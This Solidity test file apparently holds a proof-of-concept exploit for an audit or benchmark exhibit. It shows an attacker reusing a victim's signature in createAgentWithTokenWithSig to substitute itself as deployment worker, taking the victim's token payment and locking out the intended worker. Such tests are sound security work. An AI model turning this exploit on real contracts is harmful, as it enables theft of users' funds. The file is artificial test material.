// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L12_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC4);
    address internal constant INTENDED_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address internal constant OTHER_USER = address(0xBEEF);

    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment(victim);
        _registerWorkers();

        bytes32 pidBefore = keccak256("before");
        bytes32 reqBefore = _createPublicRequest(OTHER_USER, pidBefore);

        vm.prank(INTENDED_WORKER);
        bool okBefore = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidBefore, reqBefore)
        );
        assertTrue(okBefore, "before probe failed");

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pidAttack = keccak256("attack");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";
        (bytes memory sig, ) = generateSignature(pidAttack, proposal, url);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithTokenWithSig(bytes32,string,address,string,address,bytes)",
            pidAttack,
            proposal,
            ATTACKER,
            url,
            address(mockToken),
            sig
        );

        vm.prank(ATTACKER);
        bool ok = _bypass("attackerSubstitutesWorker", address(blueprint), data);
        assertTrue(ok, "attacker substitution failed");

        bytes32 reqAttack = blueprint.getLatestDeploymentRequestID(victim);
        assertTrue(reqAttack != bytes32(0), "no request created");
        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(reqAttack);
        assertEq(deployWorkerAddr, ATTACKER, "worker not substituted");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay");

        vm.prank(INTENDED_WORKER);
        bool okAfter = _probe(
            "intendedWorkerAccepts",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidAttack, reqAttack)
        );
        assertFalse(okAfter, "intended worker still accepted");
    }

    function _setupPayment(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _registerWorkers() private {
        vm.prank(INTENDED_WORKER);
        blueprint.setWorkerPublicKey(hex"01");
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"02");
    }

    function _createPublicRequest(address user, bytes32 pid) private returns (bytes32 reqID) {
        vm.prank(user);
        reqID = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "app.crestal.network");
    }
}
